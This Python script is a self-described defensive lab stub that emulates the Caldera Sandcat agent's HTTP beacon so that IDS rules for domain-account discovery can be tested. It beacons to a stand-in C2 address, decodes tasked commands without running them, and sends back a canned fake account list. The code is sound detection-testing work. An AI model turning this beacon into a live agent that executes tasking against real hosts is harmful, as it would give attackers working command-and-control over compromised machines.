#!/usr/bin/env python3
# Caldera Sandcat agent REIMPLEMENTATION (defensive lab stub). Reproduces the Sandcat HTTP contact:
# it builds the agent profile, POSTs base64(JSON) to {server}/beacon with Caldera's default
# User-Agent, receives the base64(JSON) tasking, decodes the base64 account-discovery command and
# returns an INERT canned domain-account list (no real net call, no host enumeration), then POSTs
# base64(JSON) results back to /beacon. This is NOT the real agent; it reproduces only the documented
# wire markers so IDS rules for ATT&CK T1087.002 over HTTP can be tested.
# Upstream: mitre/sandcat gocat/sandcat.go (defaults: group "red", c2 "HTTP",
#   userAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)
#   Chrome/60.0.3112.113 Safari/537.36") and gocat/contact/api.go @ 1a688193ede137bb62d99084823fefd06d7f3e7d
import base64, json, sys, time, urllib.request

SERVER = sys.argv[1] if len(sys.argv) > 1 else "http://203.0.113.102:8888"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.113 Safari/537.36"
PAW = "lab0a1"

# Inert canned result for the net-user-domain ability: a fake, non-routable domain account list.
FAKE_NET_USER_DOMAIN = ("\r\nUser accounts for \\\\DC.LAB.TEST\r\n\r\n"
  "Administrator            Guest                    krbtgt\r\n"
  "labuser                  svc-backup               helpdesk\r\n"
  "The command completed successfully.\r\n")

def profile(results=None):
    p = {"paw": PAW, "server": SERVER, "group": "red", "host": "WIN-LAB01",
         "username": "LAB\\labuser", "architecture": "amd64", "platform": "windows",
         "location": "C:\\Users\\Public\\sandcat.exe", "pid": 4242, "ppid": 500,
         "executors": ["cmd", "psh"], "privilege": "Elevated", "exe_name": "sandcat.exe",
         "host_ip_addrs": ["203.0.113.112"], "contact": "HTTP", "proxy_receivers": {},
         "deadman_enabled": False, "upstream_dest": SERVER}
    if results is not None: p["results"] = results
    return p

def beacon(prof):
    data = base64.b64encode(json.dumps(prof).encode())
    req = urllib.request.Request(SERVER + "/beacon", data=data, method="POST")
    req.add_header("User-Agent", UA)
    with urllib.request.urlopen(req, timeout=10) as r:
        body = r.read()
    return json.loads(base64.b64decode(body))

def main():
    print("[sandcat] beaconing to", SERVER + "/beacon", "as group red")
    for i in range(4):
        resp = beacon(profile())
        instrs = json.loads(resp.get("instructions", "[]"))
        print("[sandcat] beacon", i, "-> instructions:", len(instrs))
        for ins in instrs:
            cmd = base64.b64decode(ins["command"]).decode(errors="replace")
            print("[sandcat] tasked command:", cmd)
            out = FAKE_NET_USER_DOMAIN if "net user" in cmd else "(no output)"
            result = {"id": ins["id"], "output": base64.b64encode(out.encode()).decode(),
                      "status": 0, "pid": 4243}
            beacon(profile(results=[result]))
            print("[sandcat] returned", len(out), "bytes of discovery output")
        time.sleep(0.5)
    print("[sandcat] done")

if __name__ == "__main__":
    try: main()
    except Exception as e: print("[sandcat] error:", repr(e)); sys.exit(0)
